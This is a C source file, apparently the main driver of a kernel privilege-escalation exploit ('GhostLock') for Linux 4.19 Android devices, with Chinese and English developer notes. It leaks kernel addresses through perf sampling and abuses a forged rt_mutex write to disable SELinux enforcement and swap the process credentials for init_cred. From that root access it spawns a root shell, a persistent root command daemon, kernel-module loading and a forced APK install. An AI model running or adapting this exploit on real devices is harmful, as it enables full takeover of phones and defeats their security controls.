static void *fake_watch(void *a){
    (void)a; int printed=0; unsigned long last=0;
    for(;;){
        if(g_fake){
            unsigned long v0=g_fake[0], v1=g_fake[1], v4=g_fake[4];
            if((v0|v1|v4) && (!printed || v1!=last)){
                char b[160]; int n=snprintf(b,sizeof b,"[fake] w0=%#lx w1=%#lx w4=%#lx\n",v0,v1,v4);
                int fd=open("/dev/console",O_WRONLY); if(fd>=0){ write(fd,b,n); close(fd);} 
                fwrite(b,1,n,stderr);
                printed=1; last=v1;
            }
        }
        usleep(300000);
    }
    return 0;
}
int main(int argc, char **argv)
{
    /* ★A594: mmap 证据通道 —— 一旦 task->cred 被换成假 cred，mark() 的 open/write 会被 SELinux(NULL security)打死；
     * 这里在触发前把文件映射好，之后仅用一次内存 store 记录 getuid 结果，不需要任何系统调用。 */
    if (getenv("G12_MMAP_EV")) {
        int _ef = open("/data/local/tmp/gl_ev.bin", O_RDWR | O_CREAT | O_TRUNC, 0666);
        if (_ef >= 0 && ftruncate(_ef, 4096) == 0) {
            void *_ep = mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_SHARED, _ef, 0);
            if (_ep != MAP_FAILED) {
                unsigned *_pp = (unsigned *)_ep;
                _pp[0] = 0xe0e0e0e0u; _pp[1] = 0; _pp[2] = 0; _pp[3] = 0;
                __sync_synchronize();
                g_ev = _pp;
            }
        }
    }

    if (getenv("G12_FAKE_PAGE")) {
        g_fake = mmap((void*)GL_FAKE_ADDR, 4096, PROT_READ|PROT_WRITE,
                      MAP_PRIVATE|MAP_ANONYMOUS|MAP_FIXED, -1, 0);
        if (g_fake != MAP_FAILED) {
            memset(g_fake, 0, 4096);
            printf("[fake] page mapped at %p\n", (void*)g_fake);
            pthread_t ft; pthread_create(&ft, NULL, fake_watch, NULL);
        } else { printf("[fake] mmap FIXED failed errno=%d\n", errno); g_fake=NULL; }
    }

    install_segv();
    setvbuf(stdout, NULL, _IONBF, 0);   /* 2129: 无缓冲，设备重启也能保住日志 */
    pthread_t thH, thT1, thT2, thW, thHB;
    int r1, r2, i;

    setvbuf(stdout, NULL, _IONBF, 0);
    { const char *_sh = getenv("G12_STAMP_SHIFT"); if (_sh && _sh[0]) g_stamp_shift = (int)strtol(_sh, NULL, 0); }
    { const char *_e = getenv("G12_SOFF"); if (_e && _e[0]) g_soff_base = (int)strtol(_e, NULL, 0);
      printf("[soff] STAMP_OFF base = 0x%x\n", g_soff_base); }
    /* 2130: 不再重定向到 gl12.out（重启回放会把它弄坏）；日志走调用者的重定向 */
    if (getenv("G12_OUT_REDIR")) {
        int ofd = open("/data/local/tmp/gl12.out", O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (ofd >= 0) { dup2(ofd, 1); dup2(ofd, 2); if (ofd > 2) close(ofd); }
    }
    if (argc > 1 && !strcmp(argv[1], "probe")) g_probe = 1;
    /* ★2191：泄漏调试入口（只采样统计，不做任何写） */
    if (getenv("G12_LEAKDBG")) {
        const char *_t = getenv("G12_TEXT_BASE");
        g_text = (_t && _t[0]) ? (uint64_t)strtoull(_t, NULL, 0) : KIMAGE_TEXT_BASE;
        leak_dbg();
        return 0;
    }
    else if (argc > 1 && !strcmp(argv[1], "mid")) g_probe = 2;
    else if (argc > 1 && !strcmp(argv[1], "mid2")) g_probe = 3;
    else if (argc > 1 && !strcmp(argv[1], "mid3")) g_probe = 4;
    else if (argc > 1 && !strcmp(argv[1], "leak")) g_probe = 6;
    else if (argc > 1 && !strcmp(argv[1], "zero")) g_probe = 9;
    else if (argc > 1 && !strcmp(argv[1], "collat")) g_probe = 10;
    else if (argc > 1 && !strcmp(argv[1], "readprobe")) g_probe = 8;
    else if (argc > 1 && !strcmp(argv[1], "mapcred")) g_probe = 11;
    else if (argc > 1 && !strcmp(argv[1], "perfz")) g_probe = 12;
    else if (argc > 1 && !strcmp(argv[1], "erase")) g_probe = 13;
    else if (argc > 1 && !strcmp(argv[1], "comm")) g_probe = 16;
    else if (argc > 1 && !strcmp(argv[1], "noop")) g_probe = 15;
    else if (argc > 1 && !strcmp(argv[1], "spincred")) g_probe = 17;
    else if (argc > 1 && !strcmp(argv[1], "realcred")) g_probe = 18;
    else if (argc > 1 && !strcmp(argv[1], "spinonly")) g_probe = 19;
    else if (argc > 1 && !strcmp(argv[1], "ladder")) g_probe = 22;
    else if (argc > 1 && !strcmp(argv[1], "execsh")) g_probe = 23;
    else if (argc > 1 && !strcmp(argv[1], "sudo")) g_probe = 24;
    else if (argc > 1 && !strcmp(argv[1], "forkexec")) g_probe = 25;
    else if (argc > 1 && !strcmp(argv[1], "permissive")) g_probe = 26;
    else if (argc > 1 && !strcmp(argv[1], "seldel")) g_probe = 27;
    else if (argc > 1 && !strcmp(argv[1], "root")) g_probe = 28;
    else if (argc > 1 && !strcmp(argv[1], "rootsh")) g_probe = 29;
    else if (argc > 1 && !strcmp(argv[1], "rootd")) g_probe = 30;
    else if (argc > 1 && !strcmp(argv[1], "rootd3")) g_probe = 31;
    else if (argc > 1 && !strcmp(argv[1], "credstamp")) g_probe = 40;   /* A245: fake cred 载体进程 */
    else if (argc > 1 && !strcmp(argv[1], "insmod")) g_probe = 51;
    else if (argc > 1 && !strcmp(argv[1], "sukisu")) g_probe = 52;
    /* mode 51: "insmod [ko]"  - load a module in this process, then exit
     * mode 52: "sukisu <ko> <setup.sh> [apk]" - load, then run a uid 0 setup
     *          script.  The module gets kln=<kallsyms_lookup_name> (not
     *          exported on 4.19) and level=3 (late load). */
    if (g_probe == 51 || g_probe == 52) {
        g_ko_path = (argc > 2) ? argv[2] : (g_probe == 52 ?
                    "/data/local/tmp/kernelsu-thyme.ko" : "/data/local/tmp/hello.ko");
        if (g_probe == 52 && argc > 3) g_sukisu_script = argv[3];
        if (g_probe == 52 && argc > 4) g_apk_path = argv[4];
        if (read_file_all(g_ko_path, &g_ko_buf, &g_ko_len)) {
            printf("[!] cannot stage %s: %s\n", g_ko_path, strerror(errno));
            mark("insmod-stage-failed");
            return 1;
        }
        printf("[insmod] staged %s (%zu bytes)\n", g_ko_path, g_ko_len);
        mark("insmod-staged");
    }
    printf("=== gl12: GhostLock 4.19 -> mode %d ===\n", g_probe);
    show_ids("start");

    g_sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (g_sock < 0) { perror("socket"); return 1; }

    mark("leak-start");
    if (getenv("G12_LEAK_KASLR")) { (void)leak_kaslr_slide(); }
    if (getenv("G12_LEAK_X8")) {
        (void)leak_cred_x8();
        { char _m[96]; snprintf(_m, sizeof _m, "x8-cred %s cred=%llx", g_my_cred ? "ok" : "FAIL",
            (unsigned long long)g_my_cred); mark(_m); }
        /* ★A671: 泄漏失败就别触发 —— 否则会用 g_my_cred=0 走错分支，白白浪费一次开机样本 */
        if (!g_my_cred && getenv("G12_REQUIRE_CRED")) { mark("skip-no-cred"); return 0; }
    }
    if (getenv("G12_SKIP_SLIDE")) {   /* ★A378: guest 里没有 PMU ⇒ 跳过 perf 泄漏 */
        g_text = getenv("G12_TEXT_BASE") ? (uint64_t)strtoull(getenv("G12_TEXT_BASE"), NULL, 0) : KIMAGE_TEXT_BASE;
        mark("skip-slide");
    } else if (!leak_slide()) return 1;
    /* current may be unavailable (perf register snapshots on this kernel land
     * at function entry, so getuid's x8 is the IP, not sp_el0).  The credential
     * path does not need current: we can patch the cred object itself. */
    /* current leak order.  v4 (getuid x8) is DISABLED: this kernel's perf
     * register snapshot at the sampled IP hands back the IP itself for
     * getuid's 22-byte body, which produced cur = g_text+0x5cb88 and made the
     * r2 stage write to a *code* address -> panic.  v2 (__schedule x25, with
     * x25==x20 cross-check) is authoritative and repeats exactly:
     *   0xffffffd5cdcba280 hits=62/91 x25==x20 35
     * and v1 stays as the last resort. */
    if (getenv("G12_LEAK_IN_W")) {                  /* ★A615: 泄漏已在 W 线程完成 */
        if (!g_cur) { if (!leak_current_v4()) { if (!leak_current_v2()) leak_current(); } }
        mark(g_cur ? "leak-in-w ok" : "leak-in-w failed");
    }
    else if (getenv("G12_SKIP_SLIDE")) {                 /* ★A390: 只跳 slide，仍要 g_task（cred 步骤需要） */
        if (getenv("G12_TASK_FROM_CUR")) { if (!leak_current_v2()) leak_current_v5(); }
    }
    else if (!leak_current_v4()) {     /* 2161: c1q 的 getuid x8 采样（OFF_SYS_GETUID 已本地化） */
    if (!leak_current_v2()) {
        if (!leak_current()) {
            printf("[!] current unavailable - cred-only path\n");
            g_cur = 0;
            { int _ri; for (_ri = 0; _ri < 8 && !g_cur; _ri++) {   /* \u2605A224: \u6cc4\u6f0f\u91cd\u8bd5 */
                leak_current_v4(); if (!g_cur) leak_current_v5(); if (!g_cur) leak_current();
                if (!g_cur) ms(80); }
              mark(g_cur ? "g_cur=retry-ok" : "g_cur=retry-failed"); }
        }
    }
    }
    if (g_probe == 6) {
        printf("[leak] cross-check: v2 again\n");
        if (leak_current_v2()) printf("[leak] v2#2 = 0x%llx\n", (unsigned long long)g_cur);
        printf("[leak] cross-check: v1 (sched_setscheduler x19)\n");
        {
            uint64_t first = g_cur;
            if (leak_current()) printf("[leak] v1 = 0x%llx (v2 was 0x%llx)\n",
                                       (unsigned long long)g_cur, (unsigned long long)first);
        }
        return 0;
    }

    /* waiter->task is only consumed by wake_up_process() in the
     * "lock has no owner" exit of the chain; init_task is a valid
     * task_struct that is already TASK_RUNNING, so the wake is a no-op. */
    /* ★1976：`waiter->task` 决定 no-owner 出口里 `wake_up_process(p)` 的目标。
     * `try_to_wake_up` 只做两件事：`raw_spin_lock_irqsave(&p->pi_lock)` 和读 `p->state`。
     * ⇒ 令 p = 全零 .bss 区 − 0x8c8，则两处都落在零页上：trylock 成功、state=0
     *   ⇒ `!(0 & TASK_NORMAL)` 为真 ⇒ 立刻 unlock 返回 0，不碰任何真实 task。*/
    {
        const char *_t = getenv("G12_TASK_ABS");
        const char *_r = getenv("G12_TASK_REL");
        if (getenv("G12_TASK_FROM_CUR") && g_cur) g_task = g_cur;   /* ★2391 */
        else if (_r && _r[0]) g_task = g_text + (uint64_t)strtoull(_r, NULL, 0);
        else if (_t && _t[0]) g_task = (uint64_t)strtoull(_t, NULL, 0);
        else { const char *_tsb = getenv("G12_TASK_SB");
               if (_tsb && _tsb[0]) g_task = g_stack_base + (uint64_t)strtoull(_tsb, NULL, 0);
               else                 g_task = g_text + OFF_INIT_TASK;
        { char _gt[128]; snprintf(_gt, sizeof _gt, "gtask=%llx gcur=%llx from_cur=%d",
            (unsigned long long)g_task, (unsigned long long)g_cur,
            getenv("G12_TASK_FROM_CUR") ? 1 : 0); mark(_gt); } }
    }
    if (g_probe == 15 || getenv("G12_CRED")) {
        g_my_cred = leak_cred();
        if (!g_my_cred) { printf("[!] cred leak failed\n"); return 1; }
    }

    if (g_probe == 40) return do_credstamp();          /* A245: fake cred 载体进程 */
    if (g_probe == 28 || g_probe == 29 || g_probe == 30 || g_probe == 31 ||
        g_probe == 51 || g_probe == 52) {
        /* Three writes in one process, each in its own stage:
         *   r1: *(selinux_state)      = &init_stack -> enforcing = 0
         *   r2: *(cur->cred)          = &init_cred  -> euid 0 (geteuid proves it)
         *   r3: *(cur->real_cred)     = &init_cred  -> uid 0
         * Only ->cred is written by r2, so /proc status (real_cred) still shows
         * 2000 even when the swap landed - geteuid() is the real signal.
         * Afterwards fork(): copy_creds() prepares a fresh cred object from
         * current->cred for a non-thread child, so the child has
         * cred == real_cred with uid 0 and can commit_creds/setresuid/exec
         * without tripping BUG_ON(cred != real_cred). */
        if (getenv("G12_SKIP_R1")) goto skip_r1;   /* 2162: 直接做 cred 写 */
        {
            int attempt, ok = 0;
            for (attempt = 0; attempt < (getenv("G12_ATTEMPTS") ? atoi(getenv("G12_ATTEMPTS")) : 3) && !ok; attempt++) {
                mark("r1-start");
                /* ★1975：pc=0 时 rb_erase_cached 走 `parent==0` 分支
                 *   0x996fc2c str x9,[x1]        ; root->rb_node = child
                 *   0x996fc24 str x10,[x9]       ; **child->__rb_parent_color = pc（精确写入）**
                 * ⇒ pc=0 就是"往 right 写 0"，不需要任何合法 parent。
                 * selinux_enforcing 在本机是**扁平 int**，必须写 0（写非零仍是 Enforcing）。*/
                {
                    uint64_t _r = env_u64("G12_R1_RIGHT", g_text + OFF_SELINUX_STATE);
                    const char *_rr = getenv("G12_R1_RIGHT_REL");
                    if (_rr && _rr[0]) _r = g_text + (uint64_t)strtoull(_rr, NULL, 0);
                {
                const char *_pr = getenv("G12_R1_PC_REL");
                uint64_t _pc = env_u64("G12_R1_PC", g_text + OFF_INIT_STACK);
                if (_pr && _pr[0]) _pc = g_text + (uint64_t)strtoull(_pr, NULL, 0);
                if (run_stage(_pc, _r)) {
                    mark("r1-failed"); return 3;
                }
                }
                /* 1982: single-stage stop — a repeat stage would reuse the same
                 * .bss fake lock, whose waiters tree stage 1 already polluted. */
                if (getenv("G12_R1ONLY")) {
                    char _kb[256]; long _kr;
                    memset(_kb, 0, sizeof _kb);
                    _kr = syscall(116, 3, _kb, (long)sizeof(_kb) - 1);  /* SYS_syslog READ_ALL */
                    { char _b[320]; char *_q;
                      snprintf(_b, sizeof _b, "verify klog_ret=%ld txt=%.60s", _kr, _kb);
                      for (_q = _b; *_q; _q++) if (*_q == '\n') *_q = ' ';
                      mark(_b); }
                    mark("r1-single-done");
                    /* ★2193: 判据 B 自检 —— 涂写已消费，main 这条栈可以安全 syscall。
                     * 若把 init_user_ns.uid_map.nr_extents 与 overflowuid 归零，
                     * from_kuid_munged() 会回落到 overflowuid(=0) ⇒ getuid()==0。 */
                    printf("[ids] uid=%d euid=%d gid=%d egid=%d\n",
                           (int)getuid(), (int)geteuid(), (int)getgid(), (int)getegid());
                    { char _ib[64];
                      snprintf(_ib, sizeof _ib, "ids uid=%d euid=%d",
                               (int)getuid(), (int)geteuid());
                      mark(_ib); }
                    /* 1983: do NOT exit — process teardown panics (H_B still
                     * blocked on Bf, fake-lock tree still holds a stack waiter).
                     * Park here so another process can read /dev/kmsg. */
                    for (;;) sleep(2);
                }
                }
                mark("r1-done");
                if (selinux_enforcing() == 0) {
                    ok = 1;
                    mark("r1-verified");
                } else {
                    mark("r1-noeffect-retry");
                }
            }
            if (!ok) { mark("r1-give-up"); return 3; }
            if (getenv("G12_R1ONLY")) { printf("[+] r1-only stop (enforce=%d)\n", selinux_enforcing()); mark("r1-only-stop"); return 0; }
        }
skip_r1:
        if (!g_cur) {                      /* 2162: 绝不允许带 0 进 run_stage */
            mark("g_cur=0 retry leak");
            if ((getenv("G12_NO_V6") ? 1 : !leak_current_v6()) && !leak_current_v4() && !leak_current_v5()) {
                mark("g_cur=0 ABORT");
                printf("[!] g_cur=0, abort before cred write\n");
                return 3;
            }
        }
        { char _cb[48]; snprintf(_cb, sizeof _cb, "cur=0x%llx", (unsigned long long)g_cur); mark(_cb); }
        {
            int attempt, ok = 0;
            for (attempt = 0; attempt < 3 && !ok; attempt++) {
                uint64_t _r2pc = env_u64("G12_R2_PC", g_text + OFF_INIT_CRED);
                uint64_t _r2rt = env_u64("G12_R2_RIGHT", g_cur + TASK_CRED);
                if (getenv("G12_R2_PC_CUR"))        _r2pc = g_cur  + (uint64_t)strtoull(getenv("G12_R2_PC_CUR"), NULL, 0);
                else if (getenv("G12_R2_PC_REL"))   _r2pc = g_text + (uint64_t)strtoull(getenv("G12_R2_PC_REL"), NULL, 0);
                if (getenv("G12_R2_RIGHT_CRED"))    _r2rt = g_cred_addr;
                else if (getenv("G12_R2_RIGHT_REL")) _r2rt = g_text + (uint64_t)strtoull(getenv("G12_R2_RIGHT_REL"), NULL, 0);
                if (run_stage(_r2pc, _r2rt)) {        /* A225/A247: r2 目标可用 env 指定 */
                    mark("r2-failed"); return 3;
                }
                mark("r2-done");
                if (geteuid() == 0) { ok = 1; mark("r2-verified"); }
                else mark("r2-noeffect-retry");
            }
            show_ids("after-r2(geteuid must be 0)");
            if (!ok) { mark("r2-give-up"); return 4; }
        }
        if (g_probe == 31) {
            int attempt, ok = 0;
            for (attempt = 0; attempt < 3 && !ok; attempt++) {
                uint64_t _r3pc = env_u64("G12_R3_PC", g_text + OFF_INIT_CRED);
                uint64_t _r3rt = env_u64("G12_R3_RIGHT", g_cur + 0x7e0);
                if (getenv("G12_R3_PC_CUR"))         _r3pc = g_cur  + (uint64_t)strtoull(getenv("G12_R3_PC_CUR"), NULL, 0);
                else if (getenv("G12_R3_PC_REL"))    _r3pc = g_text + (uint64_t)strtoull(getenv("G12_R3_PC_REL"), NULL, 0);
                if (getenv("G12_R3_RIGHT_CRED"))     _r3rt = g_cred_addr;
                else if (getenv("G12_R3_RIGHT_REL")) _r3rt = g_text + (uint64_t)strtoull(getenv("G12_R3_RIGHT_REL"), NULL, 0);
                if (run_stage(_r3pc, _r3rt)) {        /* A225/A248 */
                    mark("r3-failed"); return 3;
                }
                mark("r3-done");
                if (getuid() == 0) { ok = 1; mark("r3-verified"); }
                else mark("r3-noeffect-retry");
            }
            if (!ok) { mark("r3-give-up"); return 3; }
            show_ids("after-r3");
        }
        {
            long pid = syscall(__NR_clone, SIGCHLD, 0, 0, 0, 0);
            if (pid == 0) {
                if (g_probe == 51 || g_probe == 52) {
                    char params[96] = "";
                    char b[96];
                    long ir, sp;
                    int ie, st = 0;

                    /* Previous boot's ramoops records first: a panic inside
                     * init_module() reboots before anything can be read back. */
                    dump_pstore("/data/local/tmp/pstore");
                    /* MIUI blocks adb install for the shell uid but not for
                     * uid 0; a throwaway child keeps the install off this
                     * process while the module comes up below. */
                    if (g_probe == 52 && g_apk_path) {
                        sp = syscall(__NR_clone, SIGCHLD, 0, 0, 0, 0);
                        if (sp == 0) {
                            execl("/system/bin/pm", "pm", "install", "-r", g_apk_path, (char *)NULL);
                            _exit(127);
                        }
                        if (sp > 0) {
                            syscall(__NR_wait4, sp, &st, 0, 0);
                            printf("[apk] pm install -r %s -> st=%d\n", g_apk_path, st);
                            fflush(stdout);
                            ms(2000);   /* let PackageManagerService flush packages.list */
                        }
                    }
                    if (g_probe == 52)
                        snprintf(params, sizeof(params), "kln=0x%llx level=3",
                                 (unsigned long long)(g_text + OFF_KALLSYMS_LOOKUP_NAME));
                    /* only readable while the sysctl is off; see klog_save() */
                    dmesg_unrestrict();
                    ir = syscall(__NR_init_module, g_ko_buf, (unsigned long)g_ko_len, params);
                    ie = errno;
                    snprintf(b, sizeof(b), "insmod ret=%ld eno=%d", ir, ir ? ie : 0);
                    mark(b);
                    printf("[insmod] init_module = %ld (%s)\n", ir, ir ? strerror(ie) : "ok");
                    fflush(stdout);
                    klog_save("/data/local/tmp/kmsg-insmod.txt", "insmod");
                    if (ir != 0) {
                        mark(g_probe == 52 ? "sukisu-load-failed" : "insmod-failed");
                        _exit(5);
                    }
                    if (g_probe == 52 && g_sukisu_script) {
                        /* This child inherited init_cred, whose SID is the kernel
                         * domain, and system services (pm/am/cmd) are not
                         * reachable from there.  r1 left SELinux permissive, so
                         * the module's own domain can simply be entered; it
                         * exists because init_module() loaded the policy above.
                         *
                         * The script is forked rather than exec'd: init_module()
                         * restored enforcing, so this process (kernel domain) can
                         * no longer open /data/local/tmp/gl12.log, and the
                         * completion mark has to be written after the script by
                         * the one process that is still in the module's
                         * permissive domain.  An exec would replace it. */
                        int cf, w, st2 = 0;
                        long sp2;

                        cf = open("/proc/self/attr/current", O_WRONLY);
                        if (cf >= 0) {
                            w = write(cf, "u:r:ksu:s0", 11);
                            snprintf(b, sizeof(b), "ctx-ksu-%s", w == 11 ? "ok" : "ep");
                            mark(b);
                            close(cf);
                        } else {
                            mark("ctx-ksu-open-ep");
                        }
                        fflush(stdout);
                        sp2 = syscall(__NR_clone, SIGCHLD, 0, 0, 0, 0);
                        if (sp2 == 0) {
                            execl("/system/bin/sh", "sh", g_sukisu_script, (char *)NULL);
                            _exit(127);
                        }
                        if (sp2 > 0) syscall(__NR_wait4, sp2, &st2, 0, 0);
                        snprintf(b, sizeof(b), "sukisu-script st=%d", st2);
                        mark(b);
                        mark((st2 & 0xff) == 0 ? "sukisu-done" : "sukisu-failed");
                        fflush(stdout);
                        _exit((st2 & 0xff) == 0 ? 0 : 5);
                    }
                    _exit(0);
                }
                static char *const ep[] = { "PATH=/sbin:/system/sbin:/system/bin:/system/xbin", NULL };
                char *av28[] = { "sh", "-c",
                    "id; echo context=$(cat /proc/self/attr/current); "
                    "grep -E '^(Uid|Gid|CapEff)' /proc/self/status; getenforce; "
                    "touch /data/local/tmp/rootproof && chown 0:0 /data/local/tmp/rootproof && "
                    "ls -l /data/local/tmp/rootproof", NULL };
                char *av30[] = { "sh", "-c",
                    "while :; do echo $$ > /data/local/tmp/rootd.pid; "
                    "if [ -f /data/local/tmp/rootcmd.sh ]; then "
                    "mv /data/local/tmp/rootcmd.sh /data/local/tmp/rootcmd.run; "
                    "sh /data/local/tmp/rootcmd.run > /data/local/tmp/rootout 2>&1; fi; "
                    "sleep 1; done", NULL };
                char *av29[] = { "sh", "-c",
                    "id; echo context=$(cat /proc/self/attr/current); "
                    "grep -E '^(Uid|Gid|CapEff)' /proc/self/status; getenforce; "
                    "touch /data/local/tmp/rootproof && chown 0:0 /data/local/tmp/rootproof && "
                    "ls -l /data/local/tmp/rootproof; "
                    "echo '=== root shell ==='; exec /system/bin/sh", NULL };
                if (setresgid(0, 0, 0) < 0) printf("[!] child setresgid: %s\n", strerror(errno));
                if (g_probe == 30) {
                    /* detached root command channel: drop a script at
                     * /data/local/tmp/rootcmd.sh, read the root output from
                     * /data/local/tmp/rootout.  Nowhere near the dangling
                     * pi waiters, so it outlives this exploit process. */
                    setsid();
                    if (syscall(__NR_clone, SIGCHLD, 0, 0, 0, 0) == 0) {
                        execve("/system/bin/sh", av30, ep);
                        _exit(1);
                    }
                    _exit(0);
                }
                if (setresuid(0, 0, 0) < 0) printf("[!] child setresuid: %s\n", strerror(errno));
                show_ids("child");
                mark("child-exec");
                fflush(stdout);
                execve("/system/bin/sh", g_probe == 29 ? av29 : av28, ep);
                printf("[!] execve failed: %s\n", strerror(errno));
                _exit(127);
            } else {
                char b[64];
                int st = 0;
                snprintf(b, sizeof(b), "fork-pid=%ld", pid);
                mark(b);
                syscall(__NR_wait4, pid, &st, 0, 0);
                mark("wait4-done");
                printf("[+] root child exited st=%d\n", st);
                fflush(stdout);
                if (g_probe == 51 || g_probe == 52) {
                    /* Best effort only.  init_module() restored enforcing and
                     * this process is in the kernel domain, so /data/local/tmp
                     * is closed to it (avc: denied { search } shell_data_file).
                     * Switching domain would not help: /proc/<pid> was created
                     * while this process was still u:r:shell:s0, and it is that
                     * cached inode label the kernel domain cannot search.  In
                     * mode 52 the child - which is in the module's permissive
                     * domain - writes the completion mark after the script; for
                     * mode 51 run.ps1 reads /proc/modules instead. */
                    mark((st & 0xff) == 0 ? (g_probe == 52 ? "sukisu-done" : "insmod-done")
                                          : (g_probe == 52 ? "sukisu-failed" : "insmod-failed"));
                }
            }
        }
        /* Leave the way mode 28 did: exit normally.  Keeping the process alive
         * with three stage-W threads that still carry dangling pi_blocked_on
         * pointers was what preceded the last two spontaneous reboots.
         * stdout goes to gl12.out, and _exit() does not flush it. */
        fflush(stdout);
        mark("main-exit");
        _exit(0);
    }

    /* W comes up first and only reports its stack; the stage threads must not
     * start before the forged lock address is known, or they race ahead. */
    {
        static struct fset fs;
        g_fs = &fs;
        fs.L = fs.L2 = fs.M1 = fs.M2 = fs.Bf = 0;
    }
    pthread_create(&thW, NULL, w_thr, NULL);

    /* The forged rt_mutex has to live in memory that is certainly zero: an
     * empty waiter tree, owner == NULL and an unlocked wait_lock.  W's own vmap
     * stack gives us such a page once W has told us where its stack is. */
    for (i = 0; i < 3000 && !g_stack_base; i++) ms(1);
    /* 2120: 若已用 G12_FLOCK 指定假锁，不要用 g_stack_base+0x100 覆盖它
     * （guest/设备上 g_stack_base 常被 override 成假值，+0x100 会是非法地址）*/
    if (g_stack_base && !(getenv("G12_FLOCK") && getenv("G12_FLOCK")[0])) {
        g_fake_lock = g_stack_base + 0x100;
        g_zero_val  = g_stack_base + 0x200;
        g_zero_tgt  = g_stack_base + 0x208;
        printf("[+] fake lock page: 0x%llx (W stack base 0x%llx)\n",
               (unsigned long long)g_fake_lock, (unsigned long long)g_stack_base);
    } else {
        printf("[!] no stack leak, falling back to init_stack page\n");
    }
    {
        uint64_t zlock = g_fake_lock ? g_fake_lock : (g_text + OFF_INIT_STACK + 0x1000);
        uint64_t zval  = g_zero_val  ? g_zero_val  : (g_text + OFF_INIT_STACK + 0x2000);
        uint64_t ztgt  = g_zero_tgt  ? g_zero_tgt  : (g_text + OFF_INIT_STACK + 0x2008);

        if (!g_cur) (void)leak_current_v4();            /* ★2382: leak 必须在 switch 之前跑 */
        if (getenv("G12_LEAK_CRED")) {                  /* ★2447: 泄漏 cred */
            uint64_t _c = leak_cred_c1q();
            const char *_r = getenv("G12_CRED_OFF");
            if (_c && _r && _r[0]) {
                g_pc = 0;                                /* pc=0 走 parent==0 分支，精确写 0 */
                g_right = _c + (uint64_t)strtoull(_r, NULL, 0);
                printf("[cred+] cred=0x%llx off=%s -> g_right=0x%llx (g_pc=0)\n",
                       (unsigned long long)_c, _r, (unsigned long long)g_right);
            }
        }
        if (!g_cur && g_slab_cur) g_cur = g_slab_cur;
        printf("[pre] g_cur=0x%llx slab=0x%llx\n",
               (unsigned long long)g_cur, (unsigned long long)g_slab_cur);
        g_lock = zlock;                       /* always a dead zero page */
        switch (g_probe) {
        case 1:  g_pc = 0;                    g_right = g_text + OFF_SELINUX_STATE; break;
        case 2:  g_pc = g_text + OFF_INIT_CRED; g_right = ztgt;                   break;
        case 3:  g_pc = zval;                 g_right = g_cur + TASK_CRED;          break;
        case 4:  g_pc = g_text + OFF_INIT_CRED; g_right = g_task + TASK_CRED;         break;
        case 8:  g_pc = g_cur + TASK_CRED - 0x10; g_right = ztgt;                   break;
        case 9:  g_pc = 0;                    g_right = g_text + OFF_PERF_PARANOID; break;
        case 10: g_pc = g_text + OFF_RND_VA_SPACE - 8; g_right = ztgt;                 break;
        case 11: g_pc = g_text + OFF_RND_VA_SPACE;     g_right = g_cur + TASK_CRED;    break;
        case 12: g_pc = g_text + OFF_RND_VA_SPACE;     g_right = g_text + OFF_PERF_PARANOID; break;
        /* observed erase: stamp a parent so that the tie-break write lands on the
         * readable sysctl_perf_event_paranoid, keep the main write in a zero page */
        case 13: g_pc = g_text + OFF_PERF_PARANOID - 8; g_right = ztgt;               break;
        /* same page as cred but harmless field: tie-break write hits comm */
        case 16: g_pc = g_cur + TASK_CRED;             g_right = ztgt;               break;
        /* no-op cred write: the value written back is the credential the task
         * already has, so only the tie-break write (cred+8) changes anything */
        case 15: g_pc = g_my_cred;                     g_right = g_cur + TASK_CRED;  break;
        /* cred swap, but main stays in userspace afterwards: separates "the
         * new cred is broken" from "a syscall path is unhappy with it" */
        case 17: g_pc = g_text + OFF_INIT_CRED;        g_right = g_cur + TASK_CRED;  break;
        /* real_cred first: tells us whether the two cred pointers disagreeing
         * is what breaks, or the value itself */
        case 18: g_pc = g_text + OFF_INIT_CRED;        g_right = g_cur + 0x7e0;     break;
        case 19: g_pc = g_text + OFF_INIT_CRED;        g_right = g_cur + TASK_CRED;  break;
        case 22: g_pc = g_text + OFF_INIT_CRED;        g_right = g_cur + TASK_CRED;  break;
        case 23: g_pc = g_text + OFF_INIT_CRED;        g_right = g_cur + TASK_CRED;  break;
        case 24: g_pc = g_text + OFF_INIT_CRED;        g_right = g_cur + TASK_CRED;  break;
        case 25: g_pc = g_text + OFF_INIT_CRED;        g_right = g_cur + TASK_CRED;  break;
        case 26: g_pc = g_text + OFF_INIT_CRED;        g_right = g_cur + TASK_CRED;  break;
        /* disable SELinux: main write *(selinux_state) = init_stack, whose low
         * 16 bits are 0 so bytes 0 (initialized) and 1 (enforcing) become 0. */
        case 27: g_pc = g_text + OFF_INIT_STACK;       g_right = g_text + OFF_SELINUX_STATE; break;
        case 28: g_pc = g_text + OFF_INIT_CRED;         g_right = g_cur + TASK_CRED;        break;
        default: g_pc = g_text + OFF_INIT_CRED; g_right = g_cur + TASK_CRED;        break;
        }
    }
    {   /* ★2444: 绝对地址覆盖，用于写 defex 开关 */
        const char *_pa = getenv("G12_PC_ABS"), *_ra = getenv("G12_RIGHT_ABS");
        if (_pa && _pa[0]) { g_pc = strtoull(_pa, NULL, 0);
            printf("[abs] g_pc    = 0x%llx\n", (unsigned long long)g_pc); }
        if (_ra && _ra[0]) { g_right = strtoull(_ra, NULL, 0);
            printf("[abs] g_right = 0x%llx\n", (unsigned long long)g_right); }
        { const char *_rc = getenv("G12_RIGHT_FROM_CUR");   /* ★2459: g_right = g_cur + off */
          if (_rc && _rc[0]) {   /* ★2461: g_cur 必须是**非页对齐**的 task_struct */
              int _try;
              for (_try = 0; !getenv("G12_NO_RELEAK") && _try < 3 && (g_cur == 0 || (g_cur & 0xfff) == 0
                                         || ((g_cur >> 36) != 0xffffffcULL)); _try++) {
                  printf("[cur!] g_cur=0x%llx 页对齐/为空，重算(%d)\n",
                         (unsigned long long)g_cur, _try);
                  g_cur = 0;
                  (void)leak_current_v4();
                  if (!g_cur && g_slab_cur && (g_slab_cur & 0xfff)
                      && ((g_slab_cur >> 36) == 0xffffffcULL)) g_cur = g_slab_cur;
              }
              if (g_cur == 0 || (g_cur & 0xfff) == 0 || ((g_cur >> 36) != 0xffffffcULL)) {
                  printf("[cur!] 无法取得有效 task_struct，放弃写入\n");
              } else {
              g_right = g_cur + (uint64_t)strtoull(_rc, NULL, 0);
                  printf("[cur+] g_cur=0x%llx off=%s -> g_right=0x%llx\n",
                         (unsigned long long)g_cur, _rc, (unsigned long long)g_right);
              }
          } }
    }
